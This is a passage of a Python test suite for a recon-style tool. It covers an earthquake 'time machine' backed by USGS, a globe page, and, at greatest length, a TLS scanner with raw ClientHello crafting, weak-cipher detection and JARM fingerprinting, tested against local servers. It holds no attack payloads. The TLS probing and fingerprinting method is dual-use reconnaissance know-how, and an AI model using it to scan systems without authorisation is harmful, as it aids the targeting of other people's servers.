        for s in ('data-tab="globe"', 'id="tab-globe"', 'id="globe-gl"', 'id="globe-ov"', "function globeOpen", "function globeBtn",
                  "/api/globe-data", "/api/quakes", "/api/outages", "/api/claims", "earthquake.usgs.gov", "www.ransomlook.io",
                  "api.ioda.inetintel.cc.gatech.edu", "Claimed", 'id="gl-lights"', 'id="globe-full"', 'id="globe-shot"',
                  'id="i-expand"', 'id="i-camera"', "function gbLightsTex", "function gbShot", "function gbSunEl"):
            self.assertIn(s, page)
        self.assertNotIn("mapbox", page.lower())
        self.assertIn('" Show on globe"', page)
        for hook in ('src: "Coordinates"', 'src: "IBAN"', 'src: "EXIF"', 'src: "Phone number"', 'src: "Sun & shadow"'):
            self.assertIn(hook, page)


class TestTimeMachine(unittest.TestCase):
    """The globe's time machine: a USGS catalog search for a past window (answers are recorded shapes; no network)."""

    def setUp(self):
        import datetime
        dork._QH_CACHE.clear()
        self.now = datetime.datetime(2026, 12, 18, 12, 0, tzinfo=datetime.timezone.utc)

    def tearDown(self):
        dork._QH_CACHE.clear()

    @staticmethod
    def quake(t, lon, lat, mag, depth=10.0, eid="us1", place="x", tsunami=0):
        return {"id": eid, "properties": {"time": t, "mag": mag, "place": place, "tsunami": tsunami},
                "geometry": {"type": "Point", "coordinates": [lon, lat] + ([] if depth is None else [depth])}}

    def test_utc_times(self):
        import datetime
        utc = datetime.timezone.utc
        self.assertEqual(dork._utc_arg("2011-03-11T05:46:24Z"), datetime.datetime(2011, 3, 11, 5, 46, 24, tzinfo=utc))
        self.assertEqual(dork._utc_arg(" 2011-03-11 05:46 "), datetime.datetime(2011, 3, 11, 5, 46, tzinfo=utc))
        self.assertEqual(dork._utc_arg("2011-03-11"), datetime.datetime(2011, 3, 11, tzinfo=utc))
        self.assertEqual(dork._utc_arg("2011-03-11T05:46:24.123456Z").second, 24)
        for bad in ("", None, "2011-3-11", "2011-03-11T05", "2011-03-11T25:00", "2011-02-29", "0000-01-01",
                    "2011-03-11T05:46+02:00", "x2011-03-11", "２０１１-03-11"):
            self.assertIsNone(dork._utc_arg(bad), bad)

    def test_search_settings_and_parsing(self):
        feats = [self.quake(1299822384120, 142.373, 38.297, 9.1, 29.0, "usp000hvnu", "near the east coast of Honshu, Japan", 1),
                 self.quake(1299649000000, 143.28, 38.435, 7.3, 32, "us2", "off Honshu"),
                 self.quake(1299900000000, 142.0, 37.0, 4.54, None, "BAD ID!", "p" * 300),     # no depth, odd id, long place
                 self.quake(1299900000000, 142.0, 37.0, 5.0, 1e9, "us3"),                      # impossible depth: dropped, quake kept
                 self.quake(True, 1, 2, 5), self.quake(1299900000000, 1, 2, "5"),             # a flag as time, text as magnitude
                 self.quake(1299900000000, 181, 2, 5), self.quake(1299900000000, 1, 2, 11),   # off the map, impossible magnitude
                 self.quake(1199900000000, 1, 2, 5), self.quake(10 ** 400, 1, 2, 5),          # outside the window asked for
                 {"properties": {"time": 1299900000000, "mag": 5}, "geometry": None},
                 {"properties": None, "geometry": {"coordinates": [1, 2, 3]}}, "junk", None]
        seen = []

        def get(url, **k):
            seen.append((url, k))
            return json.dumps({"type": "FeatureCollection", "features": feats}).encode(), None
        r = dork.usgs_history("2011-03-09T00:00Z", "2011-03-19T00:00Z", "4.5", "38.3", "142.4", "700", _get=get, _now=self.now)
        self.assertEqual(len(seen), 1)
        url, kw = seen[0]
        self.assertTrue(url.startswith("https://earthquake.usgs.gov/fdsnws/event/1/query?"), url)
        q = {k: v[0] for k, v in urllib.parse.parse_qs(urllib.parse.urlsplit(url).query).items()}
        self.assertEqual(q, {"format": "geojson", "starttime": "2011-03-09T00:00:00", "endtime": "2011-03-19T00:00:00",
                             "minmagnitude": "4.5", "eventtype": "earthquake", "latitude": "38.3", "longitude": "142.4",
                             "maxradiuskm": "700", "orderby": "magnitude", "limit": "5000"})
        self.assertIs(kw.get("cache"), False, "a catalog search is not kept in the shared web cache")
        self.assertEqual((r["count"], r["total"], r["truncated"]), (4, 4, False))
        self.assertEqual([x[0] for x in r["q"]], sorted(x[0] for x in r["q"]), "sorted by time for the replay")
        big = r["q"][r["largest"]]
        self.assertEqual(big, [1299822384120, 38.297, 142.373, 29.0, 9.1, "near the east coast of Honshu, Japan", "usp000hvnu", 1])
        odd = [x for x in r["q"] if x[4] == 4.5][0]
        self.assertEqual((odd[3], odd[6], len(odd[5])), (None, "", 120))
        self.assertIsNone([x for x in r["q"] if x[6] == "us3"][0][3])
        self.assertEqual(r["area"], {"lat": 38.3, "lon": 142.4, "radius_km": 700.0})
        self.assertEqual((r["start"], r["end"], r["minmag"]), ("2011-03-09T00:00:00Z", "2011-03-19T00:00:00Z", 4.5))
        self.assertEqual(len(r["fields"]), len(big))
        json.dumps(r, allow_nan=False)

    def test_worldwide_window_ends_now_at_the_latest(self):
        seen = []
        r = dork.usgs_history("2026-12-11", "2027-01-01 00:00:00", 6, _get=lambda url, **k: (seen.append(url), (b'{"features": []}', None))[1],
                              _now=self.now)
        q = urllib.parse.parse_qs(urllib.parse.urlsplit(seen[0]).query)
        for k in ("latitude", "longitude", "maxradiuskm"):
            self.assertNotIn(k, q)
        self.assertEqual((q["endtime"], q["minmagnitude"]), (["2026-12-18T12:00:00"], ["6"]))
        self.assertEqual((r["count"], r["largest"], r["area"], r["end"]), (0, None, None, "2026-12-18T12:00:00Z"))

    def test_more_than_the_limit_keeps_the_strongest_and_asks_for_the_total(self):
        feats = [self.quake(1704067200000 + i * 6000, 10.0, 20.0, 4.5 + (i % 30) / 10, eid=f"us{i}") for i in range(dork.USGS_HISTORY_LIMIT)]
        body = json.dumps({"features": feats}).encode()
        calls = []

        def get(url, **k):
            calls.append(url)
            return (b'{"count": 24954, "maxAllowed": 20000}', None) if "/count?" in url else (body, None)
        r = dork.usgs_history("2024-01-01T00:00Z", "2025-01-01T00:00Z", 2.5, _get=get, _now=self.now)
        self.assertEqual(len(calls), 2)
        self.assertTrue(calls[1].startswith("https://earthquake.usgs.gov/fdsnws/event/1/count?"), calls[1])
        cq = urllib.parse.parse_qs(urllib.parse.urlsplit(calls[1]).query)
        self.assertNotIn("limit", cq); self.assertNotIn("orderby", cq)
        self.assertEqual(cq["minmagnitude"], ["2.5"])
        self.assertEqual((r["count"], r["total"], r["truncated"]), (5000, 24954, True))
        dork._QH_CACHE.clear()                         # the count failing does not lose the quakes
        r = dork.usgs_history("2024-01-01T00:00Z", "2025-01-01T00:00Z", 2.5, _now=self.now,
                              _get=lambda url, **k: (None, "down") if "/count?" in url else (body, None))
        self.assertEqual((r["count"], r["total"], r["truncated"]), (5000, None, True))

    def test_refuses_bad_search_settings_without_asking_usgs(self):
        no = lambda *a, **k: self.fail("USGS must not be asked")
        for (start, end), why in ((("", "2011-03-19"), "UTC times"), (("2011-03-09", "yesterday"), "UTC times"),
                                  (("2011-02-30", "2011-03-19"), "UTC times"), (("1899-12-31T23:59Z", "1900-01-10"), "1900 or later"),
                                  (("2011-03-19", "2011-03-09"), "end after it starts"), (("2011-03-09", "2011-03-09"), "end after it starts"),
                                  (("2027-01-01", "2027-01-02"), "not happened yet"), (("2000-01-01", "2011-01-01"), "ten years")):
            r = dork.usgs_history(start, end, _get=no, _now=self.now)
            self.assertIn(why, r["error"], (start, end))
            self.assertTrue(r["bad"])
        for mag in ("x", "nan", "inf", "-1.5", "9.6", None, ""):
            self.assertIn("minimum magnitude", dork.usgs_history("2011-03-09", "2011-03-19", mag, _get=no, _now=self.now)["error"], mag)
        for area in (("38", None, "700"), ("91", "0", "100"), ("0", "181", "100"), ("0", "0", "0.5"), ("0", "0", "20002"),
                     ("nan", "0", "100"), ("0", "x", "100"), ("0", "0", "inf")):
            r = dork.usgs_history("2011-03-09", "2011-03-19", 4.5, *area, _get=no, _now=self.now)
            self.assertIn("An area needs", r["error"], area)
        self.assertNotIn("error", dork.usgs_history("2011-03-09", "2011-03-19", "-1", "-90", "180", "20001", _now=self.now,
                                                    _get=lambda url, **k: (b'{"features": []}', None)))

    def test_unreadable_answers(self):
        for body in (b"<html>", b"[]", b'{"features": {}}', b"\xff\xfe", b'"text"', b"null"):
            dork._QH_CACHE.clear()
            r = dork.usgs_history("2011-03-09", "2011-03-19", _get=lambda url, **k: (body, None), _now=self.now)
            self.assertEqual(r, {"error": "USGS sent an unreadable answer."}, body)
        r = dork.usgs_history("2011-03-09", "2011-03-19", _get=lambda url, **k: (None, "The service is down"), _now=self.now)
        self.assertEqual(r, {"error": "The service is down"})

    def test_a_replay_played_again_is_not_downloaded_again(self):
        calls = []
        get = lambda url, **k: (calls.append(url), (b'{"features": []}', None))[1]
        a = dork.usgs_history("2011-03-09", "2011-03-19", 4.5, _get=get, _now=self.now)
        b = dork.usgs_history("2011-03-09T00:00Z", "2011-03-19T00:00:00Z", "4.5", _get=get, _now=self.now)
        self.assertEqual(len(calls), 1)
        self.assertIs(a, b)
        dork._QH_CACHE.clear()
        flaky = iter([(None, "timeout"), (b'{"features": []}', None)])    # a failure is not remembered
        self.assertIn("error", dork.usgs_history("2011-03-09", "2011-03-19", _get=lambda url, **k: next(flaky), _now=self.now))
        self.assertNotIn("error", dork.usgs_history("2011-03-09", "2011-03-19", _get=lambda url, **k: next(flaky), _now=self.now))
        for m in range(20):
            dork.usgs_history("2011-03-09", "2011-03-19", 2.5 + m / 10, _get=get, _now=self.now)
        self.assertEqual(len(dork._QH_CACHE), 12, "the cache stays small")

    def test_route(self):
        body = json.dumps({"features": [self.quake(1299822384120, 142.4, 38.3, 9.1, 29, "usp000hvnu")]}).encode()
        with mock.patch.object(dork, "_http_get", return_value=(body, None)) as g:
            st, ct, b, _ = dork.web_route("/api/quake-history?start=2011-03-09T00:00Z&end=2011-03-19T00:00Z&minmag=4.5"
                                          "&lat=38.3&lon=142.4&radius=700")
            self.assertEqual(st, 200, b[:200])
            d = json.loads(b)
            self.assertEqual((d["count"], d["area"]["radius_km"], d["q"][0][6]), (1, 700.0, "usp000hvnu"))
            self.assertIn("maxradiuskm=700", g.call_args[0][0])
            dork._QH_CACHE.clear()
            self.assertEqual(dork.web_route("/api/quake-history?start=2011-03-09&end=2011-03-19")[0], 200)
            self.assertIn("minmagnitude=4.5", g.call_args[0][0], "M4.5+ when no magnitude is given")
            self.assertNotIn("latitude", g.call_args[0][0])
        for bad in ("", "?start=2011-03-09", "?start=2011-03-09&end=2011-03-19&lat=38", "?start=2011-03-09&end=2011-03-19&minmag=99",
                    "?start=3000-01-01&end=3000-01-02"):
            st, ct, b, _ = dork.web_route("/api/quake-history" + bad)
            self.assertEqual(st, 400, bad)
            self.assertIn("error", json.loads(b))
        dork._QH_CACHE.clear()
        with mock.patch.object(dork, "_http_get", return_value=(None, "The service is down")):
            st, ct, b, _ = dork.web_route("/api/quake-history?start=2011-03-09&end=2011-03-19")
            self.assertEqual((st, json.loads(b)["error"]), (502, "The service is down"))
        taken = [dork._EXT_SLOTS.acquire(blocking=False) for _ in range(4)]
        try:
            self.assertEqual(dork.web_route("/api/quake-history?start=2011-03-09&end=2011-03-19")[0], 429)
        finally:
            for ok_ in taken:
                if ok_: dork._EXT_SLOTS.release()

    def test_page_has_the_time_machine_and_its_replays_fit_its_controls(self):
        import datetime
        page = dork.web_route("/")[2].decode()
        for s in ('id="globe-tm-btn"', 'id="globe-tm"', 'id="tm-range"', 'id="tm-play"', 'id="tm-hist"', 'id="tm-replay"', 'id="tm-speed"',
                  'id="i-play"', 'id="i-pause"', "/api/quake-history", "function tmLoad", "function tmDraw", "function tmReplay",
                  "Globe: Time machine earthquake replay", "earthquake.usgs.gov (catalog search)", "<b>Time machine</b>"):
            self.assertIn(s, page)
        spans = [int(d) for d in re.findall(r"\[(\d+), \"", re.search(r"const TM_SPANS = (\[.*?\]);", page).group(1))]
        mags = [float(v) for v in re.findall(r'<option value="([\d.]+)">', re.search(r'<select id="tm-mag".*?</select>', page, re.S).group(0))]
        rows = re.findall(r'\["([^"]+)", "([^"]+)", (\d+), (-?[\d.]+), (-?[\d.]+), (\d+), ([\d.]+)\]',
                          re.search(r"const TM_REPLAYS = \[(.*?)\];", page, re.S).group(1))
        self.assertGreaterEqual(len(rows), 7)
        for label, start, days, lat, lon, radius, mag in rows:
            self.assertIn(int(days), spans, label)
            self.assertIn(float(mag), mags, label)
            t0 = dork._utc_arg(start)
            end = (t0 + datetime.timedelta(days=int(days))).strftime("%Y-%m-%dT%H:%MZ")
            seen = []
            r = dork.usgs_history(start, end, mag, lat, lon, radius, _now=self.now,
                                  _get=lambda url, **k: (seen.append(url), (b'{"features": []}', None))[1])
            self.assertNotIn("error", r, label)
            self.assertIn(f"maxradiuskm={radius}", seen[0], label)


def _der(tag, body):
    n = len(body)
    k = (n.bit_length() + 7) // 8
    return bytes([tag]) + (bytes([n]) if n < 128 else bytes([0x80 | k]) + n.to_bytes(k, "big")) + body


def _der_oid(dotted):
    p = [int(x) for x in dotted.split(".")]
    out = bytes([40 * p[0] + p[1]])
    for v in p[2:]:
        enc = [v & 0x7F]
        v >>= 7
        while v:
            enc.append(0x80 | (v & 0x7F))
            v >>= 7
        out += bytes(reversed(enc))
    return _der(0x06, out)


def fake_cert(cn="example.test", o="Example Ltd", key="rsa", sig="1.2.840.113549.1.1.11", issuer_cn=None):
    """A structurally complete X.509 certificate (the signature bytes are not real: the reader never checks them)."""
    def name(cn_, o_):
        rdns = _der(0x31, _der(0x30, _der_oid("2.5.4.6") + _der(0x13, b"HU")))
        if o_: rdns += _der(0x31, _der(0x30, _der_oid("2.5.4.10") + _der(0x0C, o_.encode())))
        return _der(0x30, rdns + _der(0x31, _der(0x30, _der_oid("2.5.4.3") + _der(0x0C, cn_.encode()))))
    alg = _der(0x30, _der_oid(sig) + (_der(0x05, b"") if "113549" in sig else b""))
    if key == "rsa":
        rsa = _der(0x30, _der(0x02, b"\x00" + ((1 << 2047) | 12345).to_bytes(256, "big")) + _der(0x02, b"\x01\x00\x01"))
        spki = _der(0x30, _der(0x30, _der_oid("1.2.840.113549.1.1.1") + _der(0x05, b"")) + _der(0x03, b"\x00" + rsa))
    else:
        spki = _der(0x30, _der(0x30, _der_oid("1.2.840.10045.2.1") + _der_oid("1.2.840.10045.3.1.7")) + _der(0x03, b"\x00\x04" + b"\x11" * 64))
    ext = lambda oid, body, critical=False: _der(0x30, _der_oid(oid) + (_der(0x01, b"\xff") if critical else b"") + _der(0x04, body))
    exts = [ext("2.5.29.17", _der(0x30, _der(0x82, b"example.test") + _der(0x82, b"*.cdn.other.test") + _der(0x87, b"\x7f\x00\x00\x01"))),
            ext("2.5.29.19", _der(0x30, b""), True),
            ext("2.5.29.37", _der(0x30, _der_oid("1.3.6.1.5.5.7.3.1") + _der_oid("1.3.6.1.5.5.7.3.2"))),
            ext("1.3.6.1.5.5.7.1.1", _der(0x30, _der(0x30, _der_oid("1.3.6.1.5.5.7.48.1") + _der(0x86, b"http://ocsp.example.test"))
                                                + _der(0x30, _der_oid("1.3.6.1.5.5.7.48.2") + _der(0x86, b"http://ca.example.test/ca.der")))),
            ext("2.5.29.31", _der(0x30, _der(0x30, _der(0xA0, _der(0xA0, _der(0x86, b"http://crl.example.test/x.crl")))))),
            ext("1.3.6.1.5.5.7.1.24", _der(0x30, _der(0x02, b"\x05"))),
            ext("1.3.6.1.4.1.11129.2.4.2", _der(0x04, b"\x00\x0c" + b"\x00\x04abcd" + b"\x00\x04efgh")),
            ext("2.5.29.32", _der(0x30, _der(0x30, _der_oid("2.23.140.1.2.1"))))]
    tbs = _der(0x30, _der(0xA0, _der(0x02, b"\x02")) + _der(0x02, b"\x01\x23\x45") + alg + name(issuer_cn or cn, None if issuer_cn else o)
               + _der(0x30, _der(0x17, b"240101000000Z") + _der(0x18, b"20991231235959Z")) + name(cn, o) + spki + _der(0xA3, _der(0x30, b"".join(exts))))
    return _der(0x30, tbs + alg + _der(0x03, b"\x00" + b"\x55" * 64))


class _ChunkSock:
    def __init__(self, data, size): self.data, self.size = data, size
    def recv(self, n):
        out, self.data = self.data[:min(n, self.size)], self.data[min(n, self.size):]
        return out


class TestTlsDeep(unittest.TestCase):
    """The TLS check: certificate reader, raw ClientHellos, answer parsing, JARM, and local servers end to end."""

    def test_certificate_reader(self):
        c = dork.x509_info(fake_cert())
        self.assertNotIn("error", c)
        self.assertEqual((c["version"], c["serial"], c["cn"], c["o"]), (3, "12345", "example.test", "Example Ltd"))
        self.assertEqual(c["subject_dn"], "C=HU, O=Example Ltd, CN=example.test")
        self.assertEqual((c["key"], c["key_bits"], c["signature"]), ("RSA 2048 bit", 2048, "sha256WithRSAEncryption"))
        self.assertEqual((c["not_before"], c["not_after"]), ("2024-01-01 00:00:00 UTC", "2099-12-31 23:59:59 UTC"))
        self.assertEqual((c["san_dns"], c["san_ip"]), (["example.test", "*.cdn.other.test"], ["127.0.0.1"]))
        self.assertTrue(c["self_signed"]); self.assertFalse(c["ca"]); self.assertTrue(c["must_staple"])
        self.assertEqual((c["usage"], c["ocsp"], c["ca_issuers"], c["crl"], c["sct"]),
                         (["server", "client"], ["http://ocsp.example.test"], ["http://ca.example.test/ca.der"], ["http://crl.example.test/x.crl"], 2))
        self.assertTrue(c["validation"].startswith("DV"))
        e = dork.x509_info(fake_cert(key="ec", sig="1.2.840.10045.4.3.2", issuer_cn="Some CA"))
        self.assertEqual((e["key"], e["signature"], e["self_signed"], e["issuer_dn"]), ("EC P-256", "ecdsa-with-SHA256", False, "C=HU, CN=Some CA"))
        for bad in (b"", b"\x30", b"\x30\x03\x02\x01\x00", b"not a certificate at all", None):
            self.assertIn("error", dork.x509_info(bad))

    def test_certificate_reader_never_raises(self):
        import random
        rnd, base = random.Random(5), fake_cert()
        for _ in range(3000):
            m = bytearray(base)
            for _f in range(rnd.randint(1, 6)): m[rnd.randrange(len(m))] = rnd.randrange(256)
            if rnd.random() < 0.3: m = m[:rnd.randrange(len(m))]
            r = dork.x509_info(bytes(m))
            self.assertIsInstance(r, dict)
            json.dumps(r)

    def test_client_hello(self):
        legacy = [s for s in dork._TLS_SUITES if s >> 8 != 0x13]
        h = dork._tls_hello("example.com", 0x0303, legacy)
        self.assertEqual((h[0], h[1:3], int.from_bytes(h[3:5], "big")), (22, b"\x03\x01", len(h) - 5))
        self.assertEqual((h[5], len(h) - 5), (1, 512))                 # padded past the 256-511 byte range (RFC 7685)
        body = h[9:]
        self.assertEqual(body[:2], b"\x03\x03")
        i = 35 + body[34]
        n = int.from_bytes(body[i:i + 2], "big")
        self.assertEqual([int.from_bytes(body[i + 2 + k:i + 4 + k], "big") for k in range(0, n, 2)], legacy)
        i += 2 + n + 2                                                  # suites, then one compression method (null)
        exts, end = {}, i + 2 + int.from_bytes(body[i:i + 2], "big")
        i += 2
        while i < end:
            t, ln = int.from_bytes(body[i:i + 2], "big"), int.from_bytes(body[i + 2:i + 4], "big")
            exts[t] = body[i + 4:i + 4 + ln]
            i += 4 + ln
        self.assertEqual(end, len(body))
        self.assertIn(b"example.com", exts[0])
        self.assertEqual(set(exts) & {0x2B, 0x33}, set())               # no TLS 1.3 extensions in a TLS 1.2 hello
        self.assertIn(13, exts)                                         # signature_algorithms
        t13 = dork._tls_hello("example.com", 0x0304, [0x1301, 0x1302])
        self.assertIn(b"\x00\x2b\x00\x03\x02\x03\x04", t13)              # supported_versions: TLS 1.3 only
        self.assertIn(b"\x00\x33\x00\x26\x00\x24\x00\x1d\x00\x20", t13)  # an x25519 key share
        s3 = dork._tls_hello("example.com", 0x0300, [0x002F, 0x000A])
        self.assertEqual((s3[1:3], s3[9:11]), (b"\x03\x00", b"\x03\x00"))
        self.assertTrue(s3.endswith(b"\x00\x2f\x00\x0a\x01\x00"))      # SSL 3.0: no extensions at all
        self.assertNotIn(b"127.0.0.1", dork._tls_hello("127.0.0.1", 0x0303, [0x002F]))   # no SNI for an address

    def test_server_answers(self):
        import hashlib

        def sh(cipher=0xC02F, version=b"\x03\x03", exts=b"", rnd=b"\x11" * 32):
            return version + rnd + b"\x20" + b"\x22" * 32 + cipher.to_bytes(2, "big") + b"\x00" + len(exts).to_bytes(2, "big") + exts
        r = dork._tls_server_hello(sh(exts=b"\xff\x01\x00\x01\x00\x00\x05\x00\x00"))
        self.assertEqual((r["version"], r["cipher"], r["reneg"], r["ocsp"], r["hrr"]), (0x0303, 0xC02F, True, True, False))
        r = dork._tls_server_hello(sh(0x1302, exts=b"\x00\x2b\x00\x02\x03\x04", rnd=hashlib.sha256(b"HelloRetryRequest").digest()))
        self.assertEqual((r["version"], r["hrr"], r["reneg"]), (0x0304, True, False))
        self.assertIn("odd", dork._tls_server_hello(b"\x03\x03\x00"))
        # a ServerHello and a Certificate split over tiny records and tiny reads still give the whole chain
        cert = fake_cert()
        certs = len(cert).to_bytes(3, "big") + cert
        flight = (b"\x02" + len(sh()).to_bytes(3, "big") + sh() + b"\x0b" + (len(certs) + 3).to_bytes(3, "big")
                  + (len(certs)).to_bytes(3, "big") + certs + b"\x0e\x00\x00\x00")
        recs = b"".join(b"\x16\x03\x03" + len(flight[k:k + 7]).to_bytes(2, "big") + flight[k:k + 7] for k in range(0, len(flight), 7))
        a = dork._tls_read_answer(_ChunkSock(recs, 3), True, time.monotonic() + 5)
        self.assertEqual((a["version"], a["cipher"], a["chain"]), (0x0303, 0xC02F, [cert]))
        self.assertEqual(dork._tls_read_answer(_ChunkSock(b"\x15\x03\x03\x00\x02\x02\x46", 100), True, time.monotonic() + 5), {"alert": 70})
        self.assertEqual(dork._tls_read_answer(_ChunkSock(b"", 100), False, time.monotonic() + 5), {"closed": True})
        self.assertIn("odd", dork._tls_read_answer(_ChunkSock(b"HTTP/1.1 400 Bad Request\r\n\r\n", 100), False, time.monotonic() + 5))
        v = dork._tls_verdict
        self.assertEqual(v({"version": 0x0303, "cipher": 0xC02F}, 0x0303), (True, "TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256"))
        self.assertEqual(v({"version": 0x0303, "cipher": 0xC02F}, 0x0301), (False, "answered with TLS 1.2 instead"))
        self.assertEqual(v({"version": 0x0303, "cipher": 0x0005}, None, [0x0004]), (False, "picked TLS_RSA_WITH_RC4_128_SHA, which was not offered"))
        self.assertEqual(v({"alert": 40}), (False, "refused (alert: handshake_failure)"))
        self.assertEqual(v({"closed": True}), (False, "closed the connection"))
        self.assertEqual(v({"timeout": True})[0], None)
        self.assertEqual(v({"error": "refused"})[0], None)

    def test_cipher_families(self):
        fam = dork._tls_family
        self.assertEqual(fam("TLS_RSA_WITH_NULL_SHA"), {"null", "nofs"})
        self.assertEqual(fam("TLS_DH_anon_WITH_RC4_128_MD5"), {"anon", "rc4"})
        self.assertEqual(fam("TLS_RSA_EXPORT_WITH_DES40_CBC_SHA"), {"export", "des", "nofs"})
        self.assertEqual(fam("TLS_ECDHE_RSA_WITH_3DES_EDE_CBC_SHA"), {"des"})
        self.assertEqual(fam("TLS_ECDH_RSA_WITH_AES_128_GCM_SHA256"), {"nofs"})
        for good in ("TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256", "TLS_DHE_RSA_WITH_AES_256_CBC_SHA", "TLS_ECDHE_ECDSA_WITH_CHACHA20_POLY1305_SHA256"):
            self.assertEqual(fam(good), set(), good)
        for key, *_ in dork._TLS_WEAK:                                   # every family can actually be offered
            self.assertTrue(any(key in fam(n) for s, n in dork._TLS_SUITES.items() if s >> 8 != 0x13), key)
        self.assertEqual(len(set(dork._TLS_SUITES.values())), len(dork._TLS_SUITES))

    def test_jarm_building_blocks(self):
        m = dork._jarm_mung
        self.assertEqual(m([1, 2, 3, 4, 5], "REVERSE"), [5, 4, 3, 2, 1])
        self.assertEqual((m([1, 2, 3, 4, 5], "BOTTOM_HALF"), m([1, 2, 3, 4, 5, 6], "BOTTOM_HALF")), ([4, 5], [4, 5, 6]))
        self.assertEqual((m([1, 2, 3, 4, 5], "TOP_HALF"), m([1, 2, 3, 4, 5, 6], "TOP_HALF")), ([3, 2, 1], [3, 2, 1]))
        self.assertEqual((m([1, 2, 3, 4, 5], "MIDDLE_OUT"), m([1, 2, 3, 4, 5, 6], "MIDDLE_OUT")), ([3, 4, 2, 5, 1], [4, 3, 5, 2, 6, 1]))
        self.assertEqual((len(dork._JARM_ALL), len(dork._JARM_NO13), len(dork._JARM_IDX)), (69, 64, 69))
        # the cipher indexes behind the reference README's published values (2ad… salesforce.com, 27d40d… google.com)
        self.assertEqual([dork._JARM_IDX[i - 1] for i in (0x2A, 0x42, 0x27, 0x40, 0x29, 0x1D, 0x43)],
                         ["c030", "1302", "c02b", "cca9", "c02f", "c009", "1303"])
        hellos = [dork._jarm_hello("example.com", p, rnd=lambda n: b"\x00" * n, grease=lambda: b"\x0a\x0a") for p in dork._JARM_PROBES]
        for h, p in zip(hellos, dork._JARM_PROBES):
            self.assertEqual(int.from_bytes(h[3:5], "big"), len(h) - 5)
            self.assertEqual(h[1:3], {"TLS_1.3": b"\x03\x01", "TLS_1.2": b"\x03\x03", "TLS_1.1": b"\x03\x02"}[p[0]])
            self.assertEqual(b"\x00\x2b" in h[-40:], p[0] == "TLS_1.3" or p[5] == "1.2_SUPPORT")
            has_versions = p[0] == "TLS_1.3" or p[5] == "1.2_SUPPORT"
            self.assertEqual(h.count(b"\x0a\x0a"), (3 + has_versions) if p[3] else 0)   # GREASE: suites, extensions, key share (+ versions)
        self.assertTrue(hellos[0].endswith(b"\x00\x2b\x00\x07\x06\x03\x03\x03\x02\x03\x01"))   # 1.2 support, reversed
        self.assertIn(b"\x02hq\x03h2c\x02h2", hellos[0])                  # ALPN reversed in the first probe
        self.assertNotIn(b"http/1.1", hellos[3])                          # the rare-ALPN probe
        import hashlib
        self.assertEqual(hashlib.sha256(b"".join(hellos)).hexdigest()[:16], "6082ace2bc5ade01")   # regression pin for the exact bytes

    def test_jarm_reading_and_hash(self):
        import hashlib

        def record(exts, cipher=b"\xc0\x2f", tail=b""):
            body = b"\x03\x03" + b"\x11" * 32 + b"\x20" + b"\x22" * 32 + cipher + b"\x00" + (len(exts).to_bytes(2, "big") + exts if exts is not None else b"")
            hs = b"\x02" + len(body).to_bytes(3, "big") + body
            return b"\x16\x03\x03" + len(hs).to_bytes(2, "big") + hs + tail
        exts = b"\xff\x01\x00\x01\x00" + b"\x00\x0b\x00\x02\x01\x00" + b"\x00\x10\x00\x05\x00\x03\x02h2" + b"\x00\x17\x00\x00"
        r = dork._jarm_read
        self.assertEqual(r(record(exts)), "c02f|0303|h2|ff01-000b-0010-0017")
        self.assertEqual(r(record(None, tail=b"\x16\x03\x03\x00\x10\x0b\x00")), "c02f|0303||")   # no extensions block
        self.assertEqual(r(record(b"\x00\x10\x00\x00")), "|||")          # empty ALPN: the reference fails on it, so "|||"
        for nothing in (None, b"", b"\x15\x03\x03\x00\x02\x02\x28", b"\x17\x03\x03", record(exts)[:40]):
            self.assertEqual(r(nothing), "|||")
        self.assertEqual(r(record(exts)[:77]), "c0|0303||")             # cut inside the cipher: "|" for the extensions
        h = dork._jarm_hash
        self.assertEqual(h(",".join(["|||"] * 10)), "0" * 62)
        raw = "c02f|0303|h2|ff01-000b-0010-0017," + ",".join(["|||"] * 8) + ",abcd|0302||"
        self.assertEqual(h(raw), "29d" + "000" * 8 + "46c" + hashlib.sha256(b"h2ff01-000b-0010-0017").hexdigest()[:32])

    @unittest.skipUnless(shutil.which("openssl"), "openssl not installed")
    def test_local_servers_end_to_end(self):
        import socket, ssl, threading
        d = tempfile.mkdtemp()
        key, crt = os.path.join(d, "k.pem"), os.path.join(d, "c.pem")
        subprocess.run(["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-keyout", key, "-out", crt, "-days", "20",
                        "-subj", "/C=AU/ST=Some-State/O=Internet Widgits Pty Ltd/CN=localhost",
                        "-addext", "subjectAltName=DNS:localhost,DNS:www.example.test"], check=True, capture_output=True)
        servers = []

        def serve(ciphers, lo=ssl.TLSVersion.TLSv1_2, hi=None):
            ls = socket.socket()
            ls.bind(("127.0.0.1", 0)); ls.listen(64)
            servers.append(ls)

            def handle(c):
                try:
                    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
                    if ciphers: ctx.set_ciphers(ciphers)
                    ctx.load_cert_chain(crt, key)
                    ctx.minimum_version = lo
                    if hi: ctx.maximum_version = hi
                    c.settimeout(5)
                    with ctx.wrap_socket(c, server_side=True) as t: t.recv(1)
                except Exception:
                    pass
                finally:
                    c.close()

            def loop():
                while True:
                    try: c, _ = ls.accept()
                    except OSError: return
                    threading.Thread(target=handle, args=(c,), daemon=True).start()
            threading.Thread(target=loop, daemon=True).start()
            return ls.getsockname()[1]
        try:
            port = serve("ECDHE+AESGCM:ECDHE+CHACHA20")
            r = dork.tls_info("localhost", port, timeout=5, allow_private=True)
            acc = {p["version"]: p["accepted"] for p in r["protocols"]}
            self.assertEqual(acc, {"SSL 3.0": False, "TLS 1.0": False, "TLS 1.1": False, "TLS 1.2": True, "TLS 1.3": True})
            self.assertEqual({w["key"]: w["accepted"] for w in r["weak"]}, {k: False for k, *_ in dork._TLS_WEAK})
            self.assertFalse(r["verified"]); self.assertIn("self", r["verify_error"])
            self.assertEqual((r["cert"]["cn"], r["cert"]["key"], len(r["chain"]), r["secure_renegotiation"]), ("localhost", "RSA 2048 bit", 1, True))
            self.assertEqual(r["other_domains"], ["www.example.test"])
            titles = [f["title"] for f in r["findings"]]
            self.assertEqual(titles[0], "The certificate is not trusted")
            self.assertIn("Default or placeholder certificate", titles)
            self.assertNotIn("No TLS 1.3", titles)
            self.assertRegex(r["jarm"], r"^[0-9a-f]{62}$")
            self.assertEqual(dork.jarm_fingerprint("127.0.0.1", port)["jarm"], r["jarm"])     # the same answer twice
            self.assertTrue(any("ssl.jarm" in u for _, u in r["links"]))
            # an old-style server: static RSA only, TLS 1.2 at most
